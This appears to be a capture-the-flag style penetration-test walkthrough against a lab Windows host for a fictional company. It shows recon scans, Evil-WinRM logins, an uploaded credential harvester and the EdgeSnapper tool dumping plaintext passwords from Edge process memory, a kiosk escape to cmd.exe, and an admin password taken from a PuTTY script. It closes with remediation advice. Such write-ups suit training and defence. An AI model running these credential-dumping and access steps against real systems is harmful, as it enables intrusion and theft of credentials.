# EDGE
## Overview

Vantara is a private company formed in 2024 by Billionaire Blairo Maggi's nephew, Ênio Rezende, under the Hut 8 / private equity umbrella. It operates as a hyperscale data center and AI infrastructure company.

Vantara is positioning itself as a vertically integrated AI infrastructure provider owning the physical layer (land, power, buildings) through to the compute layer competing in the same space as CoreWeave, DataBank, and similar operators.

You have been asked to conduct a Penetration Test against the organization.

## Initial Access
assumed breach
Username: jmorris
Password: Fabricat!on2024

## Reconnaissance

```bash
┌──(kli㉿wallhid3r)-[~/hsm/edge]
└─$ nmap -sC -sV -T4 <DC-IP> -oN nmapscanTCP.txt
```

## Results

The presence of SMB, RDP, and WinRM indicates
that the target is a Windows machine with remote
administration services enabled.

There is no evidence that the target is a domain controller.

### Service Discovery

The Nmap scan revealed four open TCP ports
associated with Windows networking and remote
management services.

| Port | Protocol | Service |
|------|----------|---------|
| 135  | TCP | Microsoft RPC |
| 445  | TCP | SMB |
| 3389 | TCP | Remote Desktop Protocol (RDP) |
| 5985 | TCP | Windows Remote Management (WinRM) |

### Target Information

| Attribute | Value |
|-----------|-------|
| Hostname | VantaraOps |
| Domain (Reported) | VantaraOps |
| DNS Computer Name | VantaraOps |
| NetBIOS Computer Name | VANTARAOPS |
| NetBIOS Domain | VANTARAOPS |
| OS | Microsoft Windows (Build 26100) |
| OS Version | 10.0.26100 |
| SMB Dialect | 3.1.1 |
| SMB Signing | Enabled but not required |

## Enumeration
Using the provided domain credentials, I performed
authenticated SMB enumeration with NetExec to identify
accessible network shares.

```bash
┌──(kli㉿wallhid3r)-[~/hsm/edge]
└─$ nxc smb <DC-IP> -u 'jmorris' -p 'Fabricat!on2024' --shares

```
#### Results

 Share | Permissions | Description |
|-------|-------------|-------------|
| ADMIN$ | None reported | Remote administration |
| C$ | None reported | Default administrative share |
| IPC$ | READ | Inter-process communication |
| VantaraOps | READ,WRITE | Share |

---
## Enumeration Countinued
```bash
┌──(kli㉿wallhid3r)-[~/hsm/edge]
└─$ rustscan -a <DC-IP> -- -A
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Scanning ports like it's my full-time job. Wait, it is.

[~] The config file is expected to be at "/home/kli/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'. 
Open <DC-IP>:135
Open <DC-IP>:445
Open <DC-IP>:3389
Open <DC-IP>:5985
Open <DC-IP>:49670

```
We could get into shell on machine by evil-winrm
```bash
*Evil-WinRM* PS C:\Kiosk> type "C:/Kiosk/svc_vdi_kiosk.ps1"
taskkill /f /im explorer.exe

Start-Process "C:\Program Files\Vantara\OperationsPortal\VantaraOpsPortal.exe"

```
## Cool Tool - DUMPING CREDS IN PLAIN TEXT FROM EDGE PROCESS
Edge Snapper creds dump
https://github.com/Dragkob/EdgeSnapper/tree/main


```bash
──(kli㉿wallhid3r)-[~/hsm/edge]
└─$ evil-winrm -i <DC-IP> -u 'jmorris' -p 'Fabricat!on2024'
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> upload /home/kli/hsm/edge/credHarvester.ps1
                                        
Info: Uploading /home/kli/hsm/edge/credHarvester.ps1 to C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents\credHarvester.ps1
                                        
Data: 3296 bytes of 3296 bytes copied
                                        
Info: Upload successful!
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> ls


    Directory: C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        12/14/2026   5:42 PM           2472 credHarvester.ps1
-a----        12/14/2026   5:35 PM        1310400 edgeSnapper.exe
-a----        12/14/2026   5:39 PM              5 transfer.txt


*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> "C:/Users/jmorris.EC2AMAZ-RF8VAN5/Documents/credHarvester.ps1"
C:/Users/jmorris.EC2AMAZ-RF8VAN5/Documents/credHarvester.ps1
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> ls


    Directory: C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        12/14/2026   5:42 PM           2472 credHarvester.ps1
-a----        12/14/2026   5:35 PM        1310400 edgeSnapper.exe
-a----        12/14/2026   5:39 PM              5 transfer.txt


*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> "C:/Users/jmorris.EC2AMAZ-RF8VAN5/Documents/edgeSnapper.exe"
C:/Users/jmorris.EC2AMAZ-RF8VAN5/Documents/edgeSnapper.exe
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> ./edgeSnapper.exe
[*] Scanning processes for msedge.exe
[+] Found msedge.exe at PID 6204

[*] Creating handle to process 6204
[+] Handle to process acquired!

[*] Attempting Process Snapshot...
[+] Process successfully Snapshotted!

[*] Scanning frozen snapshot regions...
------------------------------------------
Username/eMail: sburns
Password:       875&%(#@hjdJFU823kFKh8234
------------------------------------------
Username/eMail: jmorris
Password:       1qazxsw2!QAZXSW@
------------------------------------------
Username/eMail: jmorris
Password:       JFH823*&%^&21jdsf823&$*sjksa812723
------------------------------------------
Username/eMail: svc_vdi
Password:       V@ntara#Ops1
------------------------------------------
Username/eMail: jmorris
Password:       Fabricat!on2025

[*] Task complete.
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> 

```

## Admin User compromised 
by escaping svc_vdi by button export and typing C:/windows/System32/cmd.exe ( or link to browser and type in URL the same staff )
svc_vdi_mgmt:56tyghbn%^TYGHBN

```bash
C:\Users\svc_vdi.VANTARAOPS\Documents>type putty.conf                                                                   $session = "VDI-MGMT"                                                                                                                                                                                                                           New-Item -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Force | Out-Null                                                                                                                                                           Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name HostName     -Value "10.10.10.25"     Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Protocol     -Value "ssh"             Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name PortNumber   -Value 22                Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name UserName     -Value "svc_vdi_mgmt"    Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name TerminalType -Value "xterm"           Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Compression  -Value 1                 Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name TryAgent     -Value 1                 Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name PingInterval -Value 30                Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Password     -Value "56tyghbn%^TYGHBN"                                                                                                                        Write-Host "PuTTY session '$session' created."                                                                     

```

## Checking admin user

It was in Administrators group
```powershell
C:\Users\svc_vdi.VANTARAOPS\Documents>net user svc_vdi_mgmt                                                             User name                    svc_vdi_mgmt                                                                               Full Name                                                                                                               Comment                                                                                                                 User's comment                                                                                                          Country/region code          000 (System Default)                                                                       Account active               Yes                                                                                        Account expires              Never                                                                                                                                                                                                              Password last set            5/10/2026 1:19:15 PM                                                                       Password expires             Never                                                                                      Password changeable          5/10/2026 1:19:15 PM                                                                       Password required            Yes                                                                                        User may change password     Yes                                                                                                                                                                                                                Workstations allowed         All                                                                                        Logon script                                                                                                            User profile                                                                                                            Home directory                                                                                                          Last logon                   6/28/2026 2:05:48 AM                                                                                                                                                                                               Logon hours allowed          All                                                                                                                                                                                                                Local Group Memberships      *Administrators       *Users                                                               Global Group memberships     *None                                                                                      The command completed successfully.                                                                                                                                                                                                                                                                                                                                     C:\Users\svc_vdi.VANTARAOPS\Documents>net user svc_vdi_mgmt                                                             User name                    svc_vdi_mgmt                                                                               Full Name                                                                                                               Comment                                                                                                                 User's comment                                                                                                          Country/region code          000 (System Default)                                                                       Account active               Yes                                                                                        Account expires              Never                                                                                                                                                                                                              Password last set            5/10/2026 1:19:15 PM                                                                       Password expires             Never                                                                                      Password changeable          5/10/2026 1:19:15 PM                                                                       Password required            Yes                                                                                        User may change password     Yes                                                                                                                                                                                                                Workstations allowed         All                                                                                        Logon script                                                                                                            User profile                                                                                                            Home directory                                                                                                          Last logon                   6/28/2026 2:05:48 AM                                                                                                                                                                                               Logon hours allowed          All                                                                                                                                                                                                                Local Group Memberships      *Administrators       *Users                                                               Global Group memberships     *None                                                                                      The command completed successfully.      
```
## Lateral movement
```bash
┌──(kli㉿wallhid3r)-[~/hsm/edge]
└─$ evil-winrm -i <DC-IP> -u 'svc_vdi_mgmt' -p '56tyghbn%^TYGHBN'
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\svc_vdi_mgmt\Documents> cd ../../Administrator
*Evil-WinRM* PS C:\Users\Administrator> cd Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir


    Directory: C:\Users\Administrator\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        11/14/2024   1:03 AM            470 EC2 Feedback.url
-a----        11/14/2024   1:03 AM            501 EC2 Microsoft Windows Guide.url
-a----          5/8/2026   5:15 PM           2355 Microsoft Edge.lnk
-a----         5/11/2026  11:30 AM             60 root.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
1ts_N0t_a_BuG_1ts_a_F3atur3
*Evil-WinRM* PS C:\Users\Administrator\Desktop> 

```


### Remediation

Disable the built-in Microsoft Edge password manager
through Group Policy (PasswordManagerEnabled).

Remove previously stored credentials from browser
profiles and rotate all potentially compromised passwords.

Implement an enterprise-grade password manager and
enforce multi-factor authentication (MFA), preferably
using phishing-resistant authentication methods.

Implement endpoint protection and monitoring to detect
unauthorized access to browser credential stores and
process memory.
